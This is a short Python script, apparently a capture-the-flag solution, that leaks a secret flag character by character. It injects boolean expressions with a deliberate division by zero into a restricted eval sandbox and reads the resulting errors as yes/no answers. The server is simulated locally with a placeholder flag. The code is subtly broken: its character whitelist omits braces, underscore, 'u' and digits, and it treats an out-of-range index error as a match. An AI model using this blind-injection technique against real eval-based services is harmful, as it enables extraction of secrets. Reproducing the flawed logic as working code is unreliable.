import string

# Characters allowed in the whitelist
allowed_chars = [ 
	'-', 'A', 'B', 'C', 'D', 'E', 'F', 'G', 'H', 'I', 'J', 'K', 'L', 'M', 'N', 'O', 'P', 'Q', 'R', 
	'S', 'T', 'U', 'V', 'W', 'X', 'Y', 'Z', '[', '\\', ']', '^', '`', 'a', 'b', 'c', 'd', 'e', 
	'f', 'g', 'h', 'i', 'j', 'k', 'l', 'm', 'n', 'o', 'p', 'q', 'r', 's', 't', 'v', 'w', 'x', 'y', 'z', '~',
	'!', '"', '#', '$', '%', '&', "'", '(', ')', '*', '+', ',', '/', ':', '=', '?', '@',
]

# Function to send payload and check response
def guess_char(index):
    for char in allowed_chars:
        payload = f"flag[{index}] == '{char}' and 1/0"
        # Send the payload to the server and check if the response is "yup"
        if send_payload(payload) == "yup":
            return char
    return None

# Function to simulate sending payload (replace with actual server interaction)
def send_payload(payload):
    # Simulate the server's response
    try:
        eval(payload, { '__builtins__': None, 'ord': ord, 'flag': "HTB{example_flag}" })
        return "nope"
    except:
        return "yup"

# Leak the flag
flag = ""
index = 0
while True:
    char = guess_char(index)
    if char is None:
        break
    flag += char
    index += 1
    print(f"Leaked flag so far: {flag}")